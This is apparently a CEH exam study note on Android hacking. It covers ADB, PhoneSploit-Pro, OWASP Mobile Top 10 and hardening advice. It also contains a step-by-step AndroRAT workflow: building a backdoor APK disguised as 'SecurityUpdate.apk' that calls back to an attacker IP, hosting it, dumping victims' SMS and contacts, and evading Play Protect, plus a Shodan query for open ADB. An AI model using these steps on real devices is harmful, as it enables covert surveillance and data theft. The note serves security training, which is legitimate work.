---
tags:
  - CEH-v13
  - mobile-hacking
  - android
  - ADB
  - phonesploit-pro
  - androRAT
  - APK
  - backdoor
  - RAT
  - mobile-malware
  - BYOD
  - android-security
  - AVG
aliases:
  - Hacking Mobile Platforms
  - Module 17
  - Android Hacking
date: 2026-06-25
---

# Hacking Mobile Platforms — Module 17

## Overview

Mobile devices are high-value targets because they combine:
- Personal and corporate credentials
- SMS-based 2FA codes
- Location data
- Banking/payment apps
- Camera and microphone access
- Corporate VPN and email access

**Android** dominates market share and is an open ecosystem — APKs can be sideloaded from any source, making it far more susceptible to malware delivery than iOS.

---

## Android Architecture

Android has **6 software components** across **5 layers**:

| Layer | Components |
|---|---|
| **Layer 5 (Top)** | System Apps (Contacts, Camera, Browser, etc.) |
| **Layer 4** | Java API Framework (Activity Manager, Content Providers, View System, etc.) |
| **Layer 3** | Native C/C++ Libraries + Android Runtime (ART, core libraries) |
| **Layer 2** | Hardware Abstraction Layer (HAL) |
| **Layer 1 (Bottom)** | Linux Kernel (drivers: camera, Wi-Fi, audio, Binder IPC, power management) |

**Security boundary:** Each app runs in its own Linux process with a unique UID — sandbox isolation. Apps communicate via **Binder IPC** or **Intents** with declared permissions.

---

## Android Attack Surface

### Network Attack Vectors
- **Wi-Fi (802.11)** — rogue AP, evil twin, MITM
- **Bluetooth** — Bluejacking, Bluesnarfing, Bluebugging
- **3G/4G/5G** — SS7 attacks, IMSI catchers (stingrays)
- **NFC** — relay attacks, eavesdropping on contactless payments

### Application Attack Vectors
- **Malicious APKs** — trojanized apps, fake updates, repackaged legitimate apps
- **Insecure data storage** — cleartext credentials in SharedPreferences, SQLite, logs
- **Improper session handling** — tokens stored in insecure locations
- **Unprotected IPC** — exposed Activities/Services/BroadcastReceivers
- **Reverse engineering** — APK decompilation via jadx, apktool

### Device Attack Vectors
- **ADB (Android Debug Bridge)** — TCP port 5555; developer feature left enabled
- **Rooted devices** — bypass of Android sandbox
- **Physical access** — USB debugging, forensic extraction

---

## Android Debug Bridge (ADB)

**ADB** is a command-line tool for Android development/debugging that provides:
- Shell access to the device
- File transfer (push/pull)
- App installation/uninstallation
- Log reading (`logcat`)

**Default ADB port:** **TCP 5555**

ADB can operate:
- **Via USB** — normal developer usage
- **Via TCP/IP (Wi-Fi)** — `adb connect [IP]:5555` — exploitable when left open

> [!warning] Shodan Exposure
> ADB-enabled Android devices exposed to the internet are discoverable via Shodan. Query: `port:5555 android` reveals devices with open ADB, which attackers exploit for full remote control without any authentication.

### ADB Command Reference

```bash
# Connect to a device over network
adb connect [device_IP]:5555

# List connected devices
adb devices

# Open interactive shell
adb shell

# Install APK
adb install app.apk

# Transfer file from device to attacker machine
adb pull /sdcard/Download/file.jpg /local/path/

# Transfer file to device
adb push /local/file.apk /sdcard/

# View running processes
adb shell ps

# View installed packages
adb shell pm list packages

# Launch an app by package name
adb shell monkey -p com.android.calculator2 1

# Logcat (device logs)
adb logcat
```

---

## Phase 1: Exploitation via ADB — PhoneSploit-Pro

**PhoneSploit-Pro** is a Python3 tool that automates ADB exploitation — it wraps ADB commands in a menu-driven interface, making remote Android compromise point-and-click.

### Launch and Connect

```bash
cd PhoneSploit-Pro
python3 phonesploitpro.py
# When prompted: Y (continue)
# Option 1: Connect a Device
# Enter target IP: [Android device IP]
# Connects on port 5555
```

### PhoneSploit-Pro Menu Options (Key Ones for CEH)

| Option | Action |
|---|---|
| **1** | Connect a device (via ADB on port 5555) |
| **6** | Get Screenshot (saves to specified path) |
| **8** | Download a file from device |
| **10** | Run an app (by package name) |
| **13** | List Installed Apps → List all packages |
| **14** | Access Device Shell (interactive ADB shell) |
| **23** | Open a Link on Device |
| **27** | Get Device Information |

### In-Shell Commands (Option 14)

After gaining shell access:
```bash
pwd                    # Present working directory
ls                     # List files
cd sdcard              # Navigate to SD card
cd Download            # Navigate to Downloads
ls                     # List downloaded files
exit                   # Exit shell, return to main menu
```

### Key Android Package Names (CEH Lab Targets)

| App | Package Name |
|---|---|
| Calculator | `com.android.calculator2` |
| Camera | `com.android.camera2` |
| Chrome | `com.android.chrome` |
| Settings | `com.android.settings` |
| Contacts | `com.android.contacts` |

> [!important] Exam Tip
> ADB listens on **TCP port 5555** by default when running in wireless (TCP/IP) mode. PhoneSploit-Pro exploits this to gain unauthenticated remote access to Android devices. This is a real-world threat when ADB is left enabled on production devices.

---

## Phase 2: Android RAT — AndroRAT

**AndroRAT (Android Remote Access Tool)** is a Java/Python client-server RAT:
- **Client side** — Android APK running on victim device
- **Server side** — Python script running on attacker machine
- APK **auto-starts on device boot** (persistent backdoor)
- Masquerades as legitimate apps (e.g., security updates)

### Capabilities

| Command | What It Extracts |
|---|---|
| `deviceInfo` | Device model, OS version, IMEI, carrier, network info |
| `getSMS inbox` | All SMS messages from inbox → saved to `/home/attacker/AndroRAT/Dumps/` |
| `getSMS sent` | Sent SMS messages |
| `getMACAddress` | Wi-Fi MAC address of device |
| `getCallLogs` | Full call history |
| `getContacts` | Contact list |
| `getLocation` | GPS coordinates |
| `getInstalledApps` | List of installed applications |
| `startCamera` | Activate camera and capture image |
| `startMicrophone` | Activate microphone |
| `help` | List all available commands |
| `exit` | Terminate the interpreter session |

### AndroRAT Attack Workflow

#### Step 1: Build the Malicious APK

```bash
cd AndroRAT
python3 androRAT.py --build -i [attacker_IP] -p 4444 -o SecurityUpdate.apk
```

| Flag | Meaning |
|---|---|
| `--build` | Build the malicious APK |
| `-i` | Attacker's IP address (where the APK calls back to) |
| `-p` | Listener port (default 4444) |
| `-o` | Output APK filename |

#### Step 2: Host the APK on Apache

```bash
cp SecurityUpdate.apk /var/www/html/share/
service apache2 start
# Victim accesses: http://[attacker_IP]/share/SecurityUpdate.apk
```

#### Step 3: Start the Listener

```bash
python3 androRAT.py --shell -i 0.0.0.0 -p 4444
```

| Flag | Meaning |
|---|---|
| `--shell` | Get the interpreter (listening mode) |
| `-i 0.0.0.0` | Listen on all interfaces |
| `-p` | Port to listen on (matches APK build) |

#### Step 4: Victim Installs APK

- Victim browses to `http://[attacker]/share/`
- Downloads `SecurityUpdate.apk`
- Installs via "Unknown sources" / sideloading
- App runs silently in background
- Connection appears in attacker's listener terminal

#### Step 5: Interpreter Commands

```bash
# After connection established:
help                   # List all available commands
deviceInfo             # Full device information
getSMS inbox           # Dump all inbox SMS
getMACAddress          # Get device MAC address
exit                   # Terminate session
```

### APK Delivery Techniques (Real World)

| Method | Description |
|---|---|
| **Phishing** | Send malicious APK link via SMS/email (smishing) |
| **Repackaging** | Embed RAT in legitimate app, upload to third-party stores |
| **Watering hole** | Compromise popular download sites |
| **Physical access** | USB delivery via ADB push |
| **QR code** | Encode APK URL in QR code displayed publicly |

> [!warning] Detection Risk
> Play Protect scans installed apps and may flag AndroRAT as malware. In real engagements, custom APKs use obfuscation, custom certificates, and renamed packages to evade detection. The lab demonstrates this with "INSTALL ANYWAY" bypass of Play Protect warnings.

---

## OWASP Mobile Top 10 (M-series)

CEH maps mobile attacks to OWASP Mobile Top 10:

| ID | Category |
|---|---|
| **M1** | Improper Platform Usage (misuse of platform features) |
| **M2** | Insecure Data Storage (cleartext credentials, logs) |
| **M3** | Insecure Communication (no SSL, wrong certificate validation) |
| **M4** | Insecure Authentication (weak auth, bypass) |
| **M5** | Insufficient Cryptography (weak algorithms, hardcoded keys) |
| **M6** | Insecure Authorization (IDOR, privilege escalation) |
| **M7** | Client Code Quality (buffer overflows, injection) |
| **M8** | Code Tampering (binary patching, memory modification) |
| **M9** | Reverse Engineering (decompilation, static analysis) |
| **M10** | Extraneous Functionality (hidden backdoors, test code in production) |

---

## Android-Specific Attack Types

| Attack | Description |
|---|---|
| **Man-in-the-Disk** | Abuse of External Storage (SD card) — app reads/writes to shared external storage without validation; attacker modifies data in transit between app and storage |
| **Spear Phone Attack** | Exploits smartphone's motion sensors (accelerometer/gyroscope) to eavesdrop on phone calls without microphone permission |
| **Overlay Attack** | Malicious app draws over legitimate app's UI to steal credentials (clickjacking on mobile) |
| **SMS Phishing (SMiShing)** | Malicious link or APK delivered via SMS |
| **Juice Jacking** | Malicious USB charging station exfiltrates data or installs malware |
| **Bluesnarfing** | Unauthorized access to data (contacts, emails) via Bluetooth |
| **Bluejacking** | Sending unsolicited Bluetooth messages |

---

## Phase 3: Android Security Assessment

### AVG AntiVirus

**AVG AntiVirus** scans for:
- Malware and backdoors (APKs in storage)
- Insecure app permissions
- Wi-Fi network security
- Hack/breach alerts (credential leak monitoring)

**Scan workflow:**
1. START SCAN
2. **Threats screen** → lists all detected malware files
3. RESOLVE → REMOVE individual malware files
4. App uninstalls/removes detected backdoors

> [!important] Exam Tip
> The screen in AVG that shows the list of malware detected after scanning is the **"Threats" screen**.

### Other Mobile Security Tools

| Tool | Platform | Function |
|---|---|---|
| **Certo: Anti Spyware** | Android/iOS | Spyware detection |
| **Anti Spy Detector** | Android | Detect tracking/spy apps |
| **mSpy** | Android/iOS | Parental monitoring / enterprise MDM |
| **iAmNotified** | Android | Anti-spy notification system |
| **Protectstar Anti Spy** | Android | Spyware + firewall |

---

## Defense and Countermeasures

### Device Hardening

| Control | Action |
|---|---|
| **Disable ADB in production** | Settings → Developer Options → USB Debugging OFF; never enable wireless ADB on non-dev devices |
| **Enable Play Protect** | Google's built-in malware scanner; scans installed apps |
| **Only install from Play Store** | Disable "Unknown Sources" / "Install unknown apps" |
| **Keep OS updated** | Apply security patches monthly (Android Security Bulletins) |
| **Use MDM (Mobile Device Management)** | Enforce policies on BYOD and corporate devices |
| **Enable encryption** | Full-disk encryption (enabled by default Android 6.0+) |
| **Screen lock** | PIN/password/biometric — prevent unauthorized physical access |
| **App permissions review** | Revoke unnecessary permissions (camera, mic, location) |
| **VPN** | Encrypt traffic on untrusted Wi-Fi |

### BYOD Policy Recommendations

- Containerization — separate work/personal profiles (Android Work Profile)
- Remote wipe capability via MDM
- Mandatory screen lock and encryption
- Restrict sideloading (block unknown sources via MDM policy)
- Network access control — non-compliant devices blocked from corporate resources

---

## Exam Cheatsheet

### ADB Key Facts

| Fact | Value |
|---|---|
| ADB default TCP port | **5555** |
| ADB wireless command | `adb connect [IP]:5555` |
| List installed apps | `adb shell pm list packages` |
| Pull file from device | `adb pull [remote_path] [local_path]` |
| Shodan risk | Open ADB on port 5555 = full remote access, no auth |

### AndroRAT Flags

| Flag | Meaning |
|---|---|
| `--build` | Build malicious APK |
| `-i` | Attacker IP (in APK) / Listen IP (in listener) |
| `-p` | Port number |
| `-o` | Output APK filename |
| `--shell` | Start listener / get interpreter |

### AndroRAT Interpreter Commands

| Command | Output |
|---|---|
| `deviceInfo` | Device model, OS, IMEI, carrier |
| `getSMS inbox` | All inbox SMS → saved to Dumps/ |
| `getMACAddress` | Wi-Fi MAC address |
| `getLocation` | GPS coordinates |
| `getContacts` | Contact list |
| `help` | All available commands |
| `exit` | End session |

### PhoneSploit-Pro Key Options

| Option # | Action |
|---|---|
| 1 | Connect device (ADB over TCP 5555) |
| 6 | Take screenshot |
| 8 | Download file |
| 10 | Run an app (package name) |
| 13 | List installed apps |
| 14 | Access device shell |
| 23 | Open URL on device |
| 27 | Get device info |

### Key Distinctions for CEH MCQs

| Concept | Answer |
|---|---|
| ADB default port | **TCP 5555** |
| AndroRAT APK build flag | `--build` |
| AndroRAT listener flag | `--shell` |
| AndroRAT IP flag | `-i` |
| AndroRAT port flag | `-p` |
| SMS dump command in AndroRAT | `getSMS inbox` |
| AVG malware results screen | **Threats** screen |
| PhoneSploit-Pro written in | Python3 |
| AndroRAT architecture | Java (Android client) + Python (server) |
| APK = | Android Package (application installer file) |
| Man-in-the-Disk exploits | External storage (SD card) — shared write space |
| Spear Phone uses | Motion sensors (no mic permission needed) |
| Juice Jacking via | Malicious USB charging station |
| OWASP M2 | Insecure Data Storage (cleartext creds in storage) |
| Best protection vs ADB exploit | Disable USB Debugging / ADB when not in development use |
